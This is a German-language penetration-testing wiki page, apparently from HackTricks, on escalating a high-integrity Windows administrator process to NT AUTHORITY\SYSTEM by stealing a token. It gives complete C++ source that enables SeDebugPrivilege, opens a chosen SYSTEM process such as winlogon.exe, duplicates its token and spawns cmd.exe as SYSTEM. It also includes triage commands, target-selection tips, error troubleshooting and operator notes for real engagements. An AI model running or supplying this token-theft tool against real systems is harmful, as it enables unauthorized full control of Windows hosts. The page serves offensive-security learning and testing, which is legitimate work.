# <span class="translation-source-anchor" id="seimpersonate-from-high-to-system"></span>SeImpersonate von High zu System

{{#include ../../banners/hacktricks-training.md}}

Auf dieser Seite geht es um die **manuelle** Methode, von einem **Administratorenprozess mit hoher Integritätsstufe** zu **`NT AUTHORITY\SYSTEM`** zu wechseln, indem ein **nicht geschützter SYSTEM-Prozess geöffnet, sein Token dupliziert und ein untergeordneter Prozess mit diesem Token gestartet wird**.

Wenn du nur über **`SeImpersonatePrivilege`** / **`SeAssignPrimaryTokenPrivilege`** verfügst, aber **keinen geeigneten SYSTEM-Prozess öffnen kannst**, ist der **Potato- / Named-Pipe** -Weg meist zuverlässiger:

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

Wenn du nicht nur `SYSTEM`, sondern ein **SYSTEM-Token mit möglichst vielen Berechtigungen** möchtest, sieh dir auch Folgendes an:

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>Schnelle Ersteinschätzung

Bevor du versuchst, ein Token zu stehlen, solltest du kurz den Kontext überprüfen:

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege SeAssignPrimaryTokenPrivilege"
```

Praktische Hinweise:

- Ein Admin-Token mit **hoher Integritätsstufe** reicht in der Regel aus, um **`SeDebugPrivilege` zu aktivieren** und viele nicht geschützte SYSTEM-Prozesse zu öffnen.
- **`CreateProcessWithTokenW` erfordert beim Aufrufer `SeImpersonatePrivilege`** . Wenn diese API mit `1314` fehlschlägt, wechsle zu `CreateProcessAsUserW`, nachdem du bereits ein primäres SYSTEM-Token dupliziert hast.
- Auf modernen Windows-Systemen ist **`lsass.exe` oft kein geeignetes Ziel** , da **LSA-Schutz / PPL** den Zugriff selbst für Administratoren mit `SeDebugPrivilege` blockiert. Bevorzuge **`winlogon.exe`**, **`wininit.exe`**, **`services.exe`** oder einen früh gestarteten **`svchost.exe`** , der als SYSTEM ausgeführt wird.
- Nicht jeder SYSTEM-Prozess hat ein gleich nützliches Token. Wenn du SYSTEM erhältst, aber fehlende Berechtigungen bemerkst, versuche es mit einem anderen SYSTEM-Prozess, anstatt davon auszugehen, dass die Methode nicht funktioniert.

## <span class="translation-source-anchor" id="pick-the-pid-carefully"></span>PID sorgfältig auswählen

Am zuverlässigsten funktioniert das, wenn du **einen SYSTEM-Prozess auswählst, dessen DACL Administratoren tatsächlich das Abfragen des Prozesses und Duplizieren seines Tokens erlaubt**.

Gute Kandidaten für erste Tests:

- `winlogon.exe`
- `wininit.exe`
- `services.exe`
- einige früh gestartete `svchost.exe`-Instanzen, die als SYSTEM ausgeführt werden

Standardmäßig vermeiden:

- `lsass.exe` auf Hosts, auf denen **RunAsPPL / LSA-Schutz** aktiviert ist
- geschützte / sicherheitskritische Prozesse, die selbst nach dem Aktivieren von `SeDebugPrivilege` `Access denied` zurückgeben

Mit **Process Explorer** oder **Process Hacker** mit erhöhten Rechten kannst du Kandidatenprozesse sowie ihre Tokens und ACLs untersuchen.

### Code

Der folgende Code stammt aus [diesem Artikel zu Zugriffstokens](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962). Er akzeptiert eine **Prozess-ID als Argument** und startet eine Befehlszeile **als Benutzer** dieses Prozesses.<sup>[[3]](#references)</sup>\
In einem Prozess mit hoher Integritätsstufe kannst du **die PID eines als System ausgeführten Prozesses angeben** (z. B. `winlogon`, `wininit`) und eine `cmd.exe` als SYSTEM ausführen.<sup>[[3]](#references)</sup>

```cpp
impersonateuser.exe 1234
```

```cpp:impersonateuser.cpp
// From https://securitytimes.medium.com/understanding-and-abusing-access-tokens-part-ii-b9069f432962

#include <windows.h>
#include <iostream>
#include <Lmcons.h>
BOOL SetPrivilege(
	HANDLE hToken,          // access token handle
	LPCTSTR lpszPrivilege,  // name of privilege to enable/disable
	BOOL bEnablePrivilege   // to enable or disable privilege
)
{
	TOKEN_PRIVILEGES tp;
	LUID luid;
	if (!LookupPrivilegeValue(
		NULL,            // lookup privilege on local system
		lpszPrivilege,   // privilege to lookup
		&luid))        // receives LUID of privilege
	{
		printf("[-] LookupPrivilegeValue error: %u\n", GetLastError());
		return FALSE;
	}
	tp.PrivilegeCount = 1;
	tp.Privileges[0].Luid = luid;
	if (bEnablePrivilege)
		tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
	else
		tp.Privileges[0].Attributes = 0;
	// Enable the privilege or disable all privileges.
	if (!AdjustTokenPrivileges(
		hToken,
		FALSE,
		&tp,
		sizeof(TOKEN_PRIVILEGES),
		(PTOKEN_PRIVILEGES)NULL,
		(PDWORD)NULL))
	{
		printf("[-] AdjustTokenPrivileges error: %u\n", GetLastError());
		return FALSE;
	}
	if (GetLastError() == ERROR_NOT_ALL_ASSIGNED)
	{
		printf("[-] The token does not have the specified privilege. \n");
		return FALSE;
	}
	return TRUE;
}
std::string get_username()
{
	TCHAR username[UNLEN + 1];
	DWORD username_len = UNLEN + 1;
	GetUserName(username, &username_len);
	std::wstring username_w(username);
	std::string username_s(username_w.begin(), username_w.end());
	return username_s;
}
int main(int argc, char** argv) {
	// Print whoami to compare to thread later
	printf("[+] Current user is: %s\n", (get_username()).c_str());
	// Grab PID from command line argument
	char* pid_c = argv[1];
	DWORD PID_TO_IMPERSONATE = atoi(pid_c);
	// Initialize variables and structures
	HANDLE tokenHandle = NULL;
	HANDLE duplicateTokenHandle = NULL;
	STARTUPINFO startupInfo;
	PROCESS_INFORMATION processInformation;
	ZeroMemory(&startupInfo, sizeof(STARTUPINFO));
	ZeroMemory(&processInformation, sizeof(PROCESS_INFORMATION));
	startupInfo.cb = sizeof(STARTUPINFO);
	// Add SE debug privilege
	HANDLE currentTokenHandle = NULL;
	BOOL getCurrentToken = OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &currentTokenHandle);
	if (SetPrivilege(currentTokenHandle, L"SeDebugPrivilege", TRUE))
	{
		printf("[+] SeDebugPrivilege enabled!\n");
	}
	// Call OpenProcess(), print return code and error code
	HANDLE processHandle = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, true, PID_TO_IMPERSONATE);
	if (GetLastError() == NULL)
		printf("[+] OpenProcess() success!\n");
	else
	{
		printf("[-] OpenProcess() Return Code: %i\n", processHandle);
		printf("[-] OpenProcess() Error: %i\n", GetLastError());
	}
	// Call OpenProcessToken(), print return code and error code
	BOOL getToken = OpenProcessToken(processHandle, MAXIMUM_ALLOWED, &tokenHandle);
	if (GetLastError() == NULL)
		printf("[+] OpenProcessToken() success!\n");
	else
	{
		printf("[-] OpenProcessToken() Return Code: %i\n", getToken);
		printf("[-] OpenProcessToken() Error: %i\n", GetLastError());
	}
	// Impersonate user in a thread
	BOOL impersonateUser = ImpersonateLoggedOnUser(tokenHandle);
	if (GetLastError() == NULL)
	{
		printf("[+] ImpersonatedLoggedOnUser() success!\n");
		printf("[+] Current user is: %s\n", (get_username()).c_str());
		printf("[+] Reverting thread to original user context\n");
		RevertToSelf();
	}
	else
	{
		printf("[-] ImpersonatedLoggedOnUser() Return Code: %i\n", getToken);
		printf("[-] ImpersonatedLoggedOnUser() Error: %i\n", GetLastError());
	}
	// Call DuplicateTokenEx(), print return code and error code
	BOOL duplicateToken = DuplicateTokenEx(tokenHandle, MAXIMUM_ALLOWED, NULL, SecurityImpersonation, TokenPrimary, &duplicateTokenHandle);
	if (GetLastError() == NULL)
		printf("[+] DuplicateTokenEx() success!\n");
	else
	{
		printf("[-] DuplicateTokenEx() Return Code: %i\n", duplicateToken);
		printf("[-] DupicateTokenEx() Error: %i\n", GetLastError());
	}
	// Call CreateProcessWithTokenW(), print return code and error code
	BOOL createProcess = CreateProcessWithTokenW(duplicateTokenHandle, LOGON_WITH_PROFILE, L"C:\\Windows\\System32\\cmd.exe", NULL, 0, NULL, NULL, &startupInfo, &processInformation);
	if (GetLastError() == NULL)
		printf("[+] Process spawned!\n");
	else
	{
		printf("[-] CreateProcessWithTokenW Return Code: %i\n", createProcess);
		printf("[-] CreateProcessWithTokenW Error: %i\n", GetLastError());
	}
	return 0;
}
```

## <span class="translation-source-anchor" id="useful-api--access-right-notes"></span>Nützliche Hinweise zu APIs und Zugriffsrechten

Das Beispiel verwendet `MAXIMUM_ALLOWED`, aber für echte Vorgänge ist es hilfreich, sich die erforderlichen Mindestberechtigungen zu merken:

- `OpenProcessToken()` erfordert lediglich, dass das **Prozesshandle** mit **`PROCESS_QUERY_LIMITED_INFORMATION`** geöffnet wurde.
- Für die Verwendung von `CreateProcessWithTokenW()` muss das **primäre Token-Handle** über **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`** verfügen.<sup>[[1]](#references)</sup>
- `DuplicateTokenEx()` muss ein **primäres Token** (`TokenPrimary`) erstellen, nicht nur ein Impersonation-Token.
- Wenn Sie sich bereits als SYSTEM impersoniert haben und `CreateProcessWithTokenW()` weiterhin mit `1314` fehlschlägt, versuchen Sie es stattdessen mit `CreateProcessAsUserW()`.

Das bedeutet, dass **es normalerweise unnötig ist und mehr Aufmerksamkeit erregt, den Zielprozess mit `PROCESS_ALL_ACCESS` zu öffnen** , statt lediglich die für die Tokenabfrage erforderlichen Rechte anzufordern.

## <span class="translation-source-anchor" id="error"></span>Fehler

Manchmal versuchen Sie möglicherweise, sich als System zu impersonieren, doch es funktioniert nicht und es wird eine Ausgabe wie die folgende angezeigt:

```cpp
[+] OpenProcess() success!
[+] OpenProcessToken() success!
[-] ImpersonatedLoggedOnUser() Return Code: 1
[-] ImpersonatedLoggedOnUser() Error: 5
[-] DuplicateTokenEx() Return Code: 0
[-] DupicateTokenEx() Error: 5
[-] CreateProcessWithTokenW Return Code: 0
[-] CreateProcessWithTokenW Error: 1326
```

Das bedeutet, dass Sie selbst bei einer hohen Integritätsstufe **nicht über ausreichende Berechtigungen** für diesen Zielprozess bzw. dieses Token verfügen.\
Sehen wir uns die aktuellen Administratorberechtigungen für `svchost.exe`-Prozesse mit **Process Explorer** an (oder verwenden Sie **Process Hacker**):

1. Wählen Sie einen Prozess von `svchost.exe` aus
2. Rechtsklick --> Eigenschaften
3. Klicken Sie auf der Registerkarte „Sicherheit“ unten rechts auf die Schaltfläche „Berechtigungen“.
4. Klicken Sie auf „Erweitert“.
5. Wählen Sie „Administratoren“ aus und klicken Sie auf „Bearbeiten“.
6. Klicken Sie auf „Erweiterte Berechtigungen anzeigen“.

![Code – Fehler: 6. Klicken Sie auf „Erweiterte Berechtigungen anzeigen“](<../../images/image (437).png>)

Das vorherige Bild zeigt alle Berechtigungen, die „Administratoren“ für den ausgewählten Prozess haben (wie Sie am Beispiel von `svchost.exe` sehen können, verfügen sie lediglich über „Abfrage“-Berechtigungen).

Sehen Sie sich die Berechtigungen an, die „Administratoren“ für `winlogon.exe` haben:

![Code – Fehler: Sehen Sie sich die Berechtigungen an, die „Administratoren“ für winlogon.exe haben](<../../images/image (1102).png>)

In diesem Prozess können „Administratoren“ „Arbeitsspeicher lesen“ und „Berechtigungen lesen“, wodurch Administratoren wahrscheinlich das von diesem Prozess verwendete Token impersonieren können.

### <span class="translation-source-anchor" id="common-failure-causes"></span>Häufige Fehlerursachen

- **`OpenProcess()` / `OpenProcessToken()` -> `5 (Access denied)`**: Die DACL des Prozesses blockiert den Zugriff, oder das Ziel ist **geschützt/PPL**. Wählen Sie einen anderen SYSTEM-Prozess.
- **`DuplicateTokenEx()` -> `5 (Access denied)`**: Ihr Token-Handle wurde ohne ausreichende Rechte geöffnet, oder die DACL des Ziel-Tokens verhindert das Duplizieren.
- **`CreateProcessWithTokenW()` -> `1314`**: Dem Aufrufer ist **`SeImpersonatePrivilege`** derzeit nicht aktiviert. Versuchen Sie, es zuerst zu aktivieren, oder verwenden Sie `CreateProcessAsUserW()` mit dem duplizierten primären Token.
- **`CreateProcessWithTokenW()` -> `1326`** nach vorherigen Fehlern: Das bedeutet oft lediglich, dass der vorherige Schritt zum Duplizieren bzw. zur Identitätsübernahme des Tokens fehlgeschlagen ist und daher kein verwendbares primäres Token zum Starten des untergeordneten Prozesses vorhanden ist.

## <span class="translation-source-anchor" id="operator-notes"></span>Hinweise für Bediener

- Diese Technik ist ideal, wenn Sie bereits **lokaler Administrator mit hoher Integrität** sind und einfach manuell zu SYSTEM wechseln möchten, ohne einen Dienst oder eine Named-Pipe-Coercion-Kette einzurichten.
- In gehärteten Windows-11- und Server-Umgebungen ist der **LSA-Schutz immer häufiger anzutreffen**. Daher ist ein Ablauf, der davon ausgeht, dass `lsass.exe` immer lesbar ist, anfällig. **`winlogon.exe` / `wininit.exe` / `services.exe` sind in der Regel die bessere erste Wahl**.<sup>[[2]](#references)</sup>
- Wenn Sie sich im Kontext eines **Dienstkontos** befinden und nicht auf einem Desktop mit erhöhten Administratorrechten, eignet sich die **Potato-Familie** in der Regel besser als diese Methode.



## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Microsoft: CreateProcessWithTokenW](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [SensePost: Windows-Token missbrauchen, um Active Directory ohne Zugriff auf LSASS zu kompromittieren](https://sensepost.com/blog/2022/abusing-windows-tokens-to-compromise-active-directory-without-touching-lsass/)
- [3] [Prozesstoken verstehen und missbrauchen – Teil II](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962)

{{#include ../../banners/hacktricks-training.md}}
